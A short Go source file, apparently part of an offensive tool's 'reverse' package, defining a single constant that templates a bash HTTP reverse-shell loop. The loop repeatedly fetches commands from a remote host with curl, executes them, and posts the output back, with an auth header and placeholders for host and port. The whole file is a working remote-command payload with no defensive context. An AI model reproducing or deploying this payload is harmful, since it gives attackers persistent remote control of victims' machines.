package reverse
const BashHTTPShellLoop = `bash -c 'while :; do curl -d "$(bash -c "$(curl %s-H"VC-Auth: %s" %s://%s:%d || exit)")" %s-H"VC-Auth: %s" %s://%s:%d/rx ||exit;sleep 1;done'`
